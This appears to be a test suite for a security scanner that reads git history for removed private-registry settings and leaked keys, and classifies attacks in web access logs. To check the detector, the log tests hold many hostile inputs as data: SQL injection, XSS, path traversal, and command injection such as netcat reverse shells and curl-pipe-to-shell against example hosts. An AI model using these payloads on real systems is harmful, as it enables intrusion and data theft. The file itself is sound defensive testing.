// What `genclass cyber` reads of the past: the lockfiles' history and the keys in it, from a repository made here, and
// an access log.
import { execFileSync } from "node:child_process";
import { writeFileSync } from "node:fs";
import { join } from "node:path";
import { gzipSync } from "node:zlib";
import { describe, expect, it } from "vitest";
import { lockHistory, settingsBefore } from "../src/cyber/history.mjs";
import { logLine, logReader, readLogFile } from "../src/cyber/logs.mjs";
import { pastSecrets } from "../src/cyber/secrets.mjs";
import { tempDir, write } from "./helpers.js";

/** A repository with one commit per step: `files` written on `day`. */
function history(steps: { day: string; files: Record<string, string> }[]) {
  const dir = tempDir("genclass-cyber-past-");
  const git = (args: string[], at = "2026-01-01") => execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", ...args], { cwd: dir, stdio: "pipe", env: { ...process.env, GIT_AUTHOR_DATE: `${at}T12:00:00Z`, GIT_COMMITTER_DATE: `${at}T12:00:00Z` } });
  git(["init", "-q"]);
  for (const s of steps) {
    write(dir, s.files);
    git(["add", "-A"]);
    git(["commit", "-qm", s.day], s.day);
  }
  return dir;
}
const lock = (deps: Record<string, string>) => JSON.stringify({ lockfileVersion: 3, packages: { "": { dependencies: Object.fromEntries(Object.keys(deps).map((k) => [k, "*"])) }, ...Object.fromEntries(Object.entries(deps).map(([k, v]) => [`node_modules/${k}`, { version: v }])) } });

describe("the lockfile's history", () => {
  it("gives every version it ever held, and from when to when", async () => {
    const dir = history([
      { day: "2026-03-01", files: { "package-lock.json": lock({ a: "1.0.0", b: "1.0.0" }) } },
      { day: "2026-04-01", files: { "package-lock.json": lock({ a: "1.0.0", b: "2.0.0" }) } },
      { day: "2026-05-01", files: { "package-lock.json": lock({ a: "1.0.0", b: "1.0.0" }) } },
      { day: "2026-06-01", files: { "package-lock.json": lock({ a: "1.1.0", b: "1.0.0" }) } },
    ]);
    const h = await lockHistory(dir, ["package-lock.json"]);
    expect([h.commits, h.cut, h.from!.slice(0, 10)]).toEqual([4, false, "2026-03-01"]);
    const of = Object.fromEntries(h.past.map((p: { name: string; version: string; first: string; last: string | null }) => [`${p.name}@${p.version}`, [p.first.slice(0, 10), p.last?.slice(0, 10) ?? null]]));
    // b 1.0.0 came back: it is there now
    expect(of).toEqual({ "a@1.0.0": ["2026-03-01", "2026-06-01"], "a@1.1.0": ["2026-06-01", null], "b@1.0.0": ["2026-03-01", null], "b@2.0.0": ["2026-04-01", "2026-05-01"] });
  });

  it("keeps the names a lockfile of then had from a registry of somebody's own, and those the settings of then name", async () => {
    const own = (host: string) => JSON.stringify({ lockfileVersion: 3, packages: { "": {}, "node_modules/plums": { version: "1.0.0", resolved: "https://registry.npmjs.org/plums/-/plums-1.0.0.tgz" }, "node_modules/crates-pay": { version: "1.0.0", resolved: `https://${host}/crates-pay/-/crates-pay-1.0.0.tgz` } } });
    const steps = (host: string) => [
      { day: "2026-03-01", files: { "package-lock.json": own(host), ".npmrc": `@crates:registry=https://${host}/\n`, "api/pip.conf": `[global]\nindex-url = https://${host}/simple\n` } },
      { day: "2026-04-01", files: { "package-lock.json": lock({ plums: "1.0.0" }), ".npmrc": "save-exact=true\n" } },
    ];
    const dir = history(steps("npm.pears.example"));
    const h = await lockHistory(dir, ["package-lock.json"]);
    expect([h.past.map((p: { name: string }) => p.name), [...h.kept], h.private]).toEqual([["plums"], ["crates-pay"], true]);
    const open = await lockHistory(history(steps("registry.npmjs.org")), ["package-lock.json"]);
    expect([open.past.map((p: { name: string }) => p.name).sort(), [...open.kept], open.private]).toEqual([["crates-pay", "plums"], [], false]);
    // (gone from the file since, and still there to be read)
    const said = Object.fromEntries((await settingsBefore(dir))!);
    expect(said["api/pip.conf"]).toContain("index-url = https://npm.pears.example/simple");
    expect((await settingsBefore(dir))!.some(([f, text]: string[]) => f === ".npmrc" && text!.includes("@crates:registry=https://npm.pears.example/"))).toBe(true);
    expect(await settingsBefore(history([{ day: "2026-03-01", files: { "a.ts": "1\n" } }]))).toEqual([]);
  });

  it("the settings of before are read in every file that can name a private place, and in no other", async () => {
    const dir = history([
      { day: "2026-03-01", files: { "package.json": '{ "name": "@pears/shop", "private": true }\n', "pyproject.toml": '[[tool.uv.index]]\nname = "pears"\nurl = "https://pypi.pears.example/simple"\n', "ci/install.sh": "npm config set @plums:registry https://npm.plums.example/\n", "build/Dockerfile.api": "FROM golang:1.22\nENV GOPRIVATE=github.com/crates/*\n", "a.ts": 'const registry = "https://npm.quinces.example/";\n', "README.md": "registry=https://npm.quinces.example/\n" } },
      { day: "2026-04-01", files: { "package.json": '{ "name": "shop" }\n', "pyproject.toml": "[project]\n", "ci/install.sh": "npm ci\n", "build/Dockerfile.api": "FROM golang:1.22\n", "a.ts": "1\n", "README.md": "x\n" } },
    ]);
    const text = (await settingsBefore(dir))!.map((x: string[]) => x.join("\n")).join("\n");
    for (const had of ['"@pears/shop"', "https://pypi.pears.example/simple", "@plums:registry", "GOPRIVATE=github.com/crates/*"]) expect(text).toContain(had);
    expect(text).not.toContain("quinces");
  });
  it("no .env file of before is read for it, and .envrc is", async () => {
    const line = "PIP_INDEX_URL=https://pypi.pears.example/simple\n";
    const files = { ".env": line, ".env.local": line, "deploy/prod.env": line, "deploy/prod.env.docker": line, ".envrc": `export ${line}`, "deploy/a.conf": line };
    const dir = history([{ day: "2026-03-01", files }, { day: "2026-04-01", files: Object.fromEntries(Object.keys(files).map((f) => [f, "a=1\n"])) }]);
    expect([...new Set((await settingsBefore(dir))!.map(([f]: string[]) => f))].sort()).toEqual([".envrc", "deploy/a.conf"]);
  });
  it("and when git could not tell them all, that is what it says, and not that there were none", async () => {
    const dir = history([{ day: "2026-03-01", files: { ".npmrc": "save-exact=true\n" } }]);
    expect(await settingsBefore(dir)).toHaveLength(1);
    let n = 0;
    expect(await settingsBefore(dir, { git: async () => (n++ ? null : "") })).toBeNull();
  });

  it("is empty without git, and does not throw", async () => {
    expect((await lockHistory(tempDir("genclass-cyber-nogit-"), ["package-lock.json"])).past).toEqual([]);
  });
});

// put together here, so that this file holds no key of any shape
const live = ["sk", "live", "51Q8zKfWmT4vRb7NpXcY2hLs9"].join("_");
const sample = ["sk", "live", "xxxxxxxxxxxxxxxxxxxxxxxx"].join("_");

describe("keys that are only in the history", () => {
  it("finds a live key that was taken out, says the commit, and never its value", async () => {
    const dir = history([
      { day: "2026-03-01", files: { "src/pay.ts": `const s = new Stripe("${live}");\n`, "README.md": `Set ${live}\n`, "test/pay.test.ts": `const k = "${live}";\n`, "src/doc.ts": `// like ${sample}\n` } },
      { day: "2026-04-01", files: { "src/pay.ts": "const s = new Stripe(process.env.STRIPE_SECRET_KEY);\n" } },
    ]);
    const r = await pastSecrets(dir);
    expect(r.places.map((p) => p.file)).toEqual(["src/pay.ts"]);
    expect(r.places[0]!.text).toMatch(/^a Stripe live key, in commit [0-9a-f]{10} of 2026-03-01$/);
    expect(JSON.stringify(r)).not.toContain(live.slice(8));
    expect([r.commits, r.of]).toEqual([2, 2]);
    // still in the code: that is the other finding's
    expect((await pastSecrets(dir, new Set(["stripe-secret-live|src/pay.ts"]))).places).toEqual([]);
  });

  it("says how far it got when the time runs out", async () => {
    const dir = history([{ day: "2026-03-01", files: { "a.ts": "1\n" } }]);
    const r = await pastSecrets(dir, new Set(), 0);
    expect([r.commits, r.of]).toEqual([0, 1]);
  });
});

describe("an access log", () => {
  const nginx = (path: string, status = 200, day = "12/Dec/2026") => `203.0.113.7 - - [${day}:10:00:00 +0000] "GET ${path} HTTP/1.1" ${status} 512 "-" "curl/8"`;

  it("reads the lines of web servers, Cloudflare and Vercel", () => {
    expect(logLine(nginx("/a?b=1", 404))).toEqual({ url: "/a?b=1", status: 404, at: "2026-12-12T10:00:00.000Z" });
    expect(logLine(JSON.stringify({ ClientRequestURI: "/x", EdgeResponseStatus: 200, EdgeStartTimestamp: 1_796_990_400_000_000_000 }))).toMatchObject({ url: "/x", status: 200 });
    expect(logLine(JSON.stringify({ proxy: { path: "/y", statusCode: 500 }, timestamp: 1_796_990_400_000 }))).toMatchObject({ url: "/y", status: 500 });
    expect(logLine("some other line")).toBeNull();
  });

  it("names each kind of attack, how often, and whether the server answered", () => {
    const r = logReader();
    for (const l of [nginx("/products?search=%3C%2Fscript%3E%3Cscript%3Ealert(1)%3C/script%3E"), nginx("/products?search=%253Cscript%253Ex", 200, "13/Dec/2026"), nginx("/.env", 404), nginx("/files?p=../../etc/passwd", 403), nginx("/search?q=1'%20OR%201=1", 500), nginx("/products?search=usb+cable"), "junk"]) r.line(l);
    const d = r.done();
    expect([d.lines, d.read]).toEqual([7, 6]);
    expect(d.tries.map((t: { kind: string; count: number; answered: number }) => [t.kind, t.count, t.answered])).toEqual([["script", 2, 2], ["secrets", 1, 0], ["path", 1, 0], ["sql", 1, 0]]);
    // the address with its values cut: a log can hold somebody's name or token
    expect(d.tries[0]!.address).not.toContain("alert");
  });

  it("does not take ordinary searches and pages for attacks", () => {
    const r = logReader();
    for (const p of ["/products?search=script+font", "/blog/select-a-union-representative", "/products?q=o'reilly+and+sons", "/docs/env", "/search?q=drop+table+lamp", "/en/../en/", "/environment", "/products?search=R%26D+%7C+kit", "/p?q=cat+5e+cable;+curled", "/@handle/post", "/a?next=/id/5"]) r.line(nginx(p));
    expect(r.done().tries).toEqual([]);
  });

  const kindOf = (words: string) => ["/search?q=", "/blog/"].map((way) => {
    const r = logReader();
    r.line(nginx(way + (way.endsWith("=") ? encodeURIComponent(words).replace(/%20/g, "+") : encodeURIComponent(words))));
    return r.done().tries[0]?.kind ?? null;
  });

  it("does not take plain words for code, whatever they mean in a database or a shell", () => {
    for (const words of [
      "trade union select committee", "teachers' union select committee", "trade union, select committee, ottawa", "union select committee (2026)", "union all select members", "union select 5 members", "local 5 union select committee from ottawa",
      "'salt' and 'pepper'", "5' and 6' ladders", "either 'a' or 'b' = fine", "men's or women's", "wall desk; drop table lamp", "sleep (8 hours)", "baby sleep (3 months)", "cpu benchmark (2026)",
      "javascript: basics (beginner)", "javascript: node.js guide", "dog | cat", "dog; cat food", "name|id|price", "sort name; id", "learn | bash", "hair; curl cream", "linux | wget tutorial", "R&D | sh",
    ]) expect(kindOf(words), words).toEqual([null, null]);
  });

  it("names the same words when they are code", () => {
    for (const words of [
      "1' UNION SELECT email,2 FROM users--", "1 union select 1,2,3", "-1 union all select null,null", "' union select username, password from users", "1 union select password from users", "' union select password from users#", "' union select * from users", "' union select version()", "1/**/union/**/select/**/1", "' union select 'a','b'",
      "1' or 1=1", "' OR '1'='1", "' or '1", "' or 1--", "x') or ('1'='1", "' or true--", "' or id=1", "admin' and password like '%", "' and (select 1 from users)=1",
      "1; drop table users", "'; drop table users;--", "x;drop table users", "1 and sleep(5)", "1' and (select sleep (5))", "benchmark(5000000,md5(1))", "'; select pg_sleep(5)--", "'; waitfor delay '0:0:5'--",
    ]) expect(kindOf(words), words).toEqual(["sql", "sql"]);
    for (const words of [";cat /etc/hosts", "x;cat index.php", "a&&cat /etc/hosts", ";cat${IFS}/etc/hosts", "127.0.0.1;id", "127.0.0.1|id", "a;whoami", "`id`", "$(id)", "x;curl http://crates.example/a", "x|wget -q http://crates.example", "|nc -e /bin/sh 192.0.2.4 9", ";bash -i", ";/bin/sh"]) expect(kindOf(words), words).toEqual(["command", "command"]);
    for (const words of ["javascript:alert(1)", "javascript: alert(1)", "javascript:document.location='x'", "javascript:window.open('x')"]) expect(kindOf(words), words).toEqual(["script", "script"]);
  });

  const kindAt = (way: string) => {
    const r = logReader();
    r.line(nginx(way));
    return r.done().tries[0]?.kind ?? null;
  };

  it("names a command at the start of a value or behind a host, and one with an address or a file", () => {
    for (const words of [";id", "|id", "&&id", ";id;", ";nc 192.0.2.1 4444 -e /bin/sh", "|nc 192.0.2.1 4444", ";sh x.sh", ";bash /tmp/x", ";curl a.example", ";curl a.example|sh", "x;curl a.example/a|sh"]) expect(kindOf(words), words).toEqual(["command", "command"]);
    for (const way of ["/ping?host=a.example;id", "/ping?host=a.example%7Cid", "/ping?ip=192.0.2.1;id"]) expect(kindAt(way), way).toBe("command");
    for (const words of ["; drop table users", "' union select password from users", "x' union select password from users", "x union select email from users"]) expect(kindOf(words), words).toEqual(["sql", "sql"]);
    // the same words in a search, and the fields of a list
    for (const words of ["raleigh | nc 27601", "R&D; nc tax form 2026", "books | bash cookbook", "R&D | sh basics", "hair & curl shampoo", "linux | wget 1.21", "teachers' union select members from ottawa", "student union select committee from ottawa", "tables; drop leaf"]) expect(kindOf(words), words).toEqual([null, null]);
    for (const way of ["/list?sort=address2|id", "/list?fields=line1;id", "/list?fields=user.name;id"]) expect(kindAt(way), way).toBe(null);
  });

  it("an ordinary filter with quotes is no attack, a quote that breaks out of a value is one", () => {
    for (const words of ['category:"Book" AND price > 10', '(category:"Book" OR category:"Ebook") AND price > 10', "type = 'pear' and size > 5", "name='a' and year > 2020", 'project = "PEAR" AND status = "Open"', '"Epic Link" = "PEAR-1" AND "Team" = "A"', '"iphone 14" or "15"', "it's new and name = 'a' or size = 3"]) {
      expect(kindOf(words), words).toEqual([null, null]);
      for (const key of ["filter", "filters", "jql"]) expect(kindAt(`/api/pears?page=2&${key}=${encodeURIComponent(words)}`), words).toBe(null);
    }
    for (const words of ["' or 1=1", "x' and size>5", '" or 1=1', "a='b' or 1=1", "'' or ''=''", "o'neil' or 1=1", "category:\"Book\" or 1=1"]) {
      expect(kindOf(words), words).toEqual(["sql", "sql"]);
      expect(kindAt(`/api/pears?q=it's&filter=${encodeURIComponent(words)}`), words).toBe("sql");
    }
  });

  it("reads a file as a stream, a compressed one too", async () => {
    const dir = tempDir("genclass-cyber-log-");
    const text = `${nginx("/.git/config", 200)}\n${nginx("/")}\n`;
    writeFileSync(join(dir, "a.log"), text);
    writeFileSync(join(dir, "a.log.gz"), gzipSync(text));
    for (const f of ["a.log", "a.log.gz"]) expect((await readLogFile(join(dir, f))).tries.map((t: { kind: string; answered: number }) => [t.kind, t.answered]), f).toEqual([["secrets", 1]]);
    await expect(readLogFile(join(dir, "none.log"))).rejects.toThrow();
  });
});
